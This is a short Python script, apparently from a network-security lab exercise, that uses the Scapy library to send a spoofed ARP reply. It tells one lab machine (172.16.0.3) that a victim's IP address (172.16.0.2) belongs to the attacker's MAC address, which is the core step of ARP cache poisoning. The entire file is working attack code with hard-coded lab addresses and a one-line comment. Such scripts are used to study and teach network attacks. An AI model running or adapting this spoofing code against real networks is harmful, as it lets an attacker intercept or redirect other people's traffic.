#!/usr/bin/python3 
from scapy.all import *

#Victim Machine - target
VM03_IP  = "172.16.0.2"
VM03_MAC = "00:50:56:95:7a:e0" 

#Destination Machine
VM02_IP   = "172.16.0.3"
VM02_MAC  = "00:50:56:95:96:fe"

#MAC Addr of the Attacker Machine
VM01_ATTACKER_MAC = "00:50:56:95:5b:91"

print("Sending spoofed arp reply...")

ether     = Ether()
ether.dst = VM02_MAC
ether.src = VM01_ATTACKER_MAC

arp       = ARP()
arp.psrc  = VM03_IP
arp.hwsrc = VM01_ATTACKER_MAC
arp.pdst  = VM02_IP
arp.op    = 2            # 2 basically change the phase to send reply
frame     = ether/arp
sendp(frame)
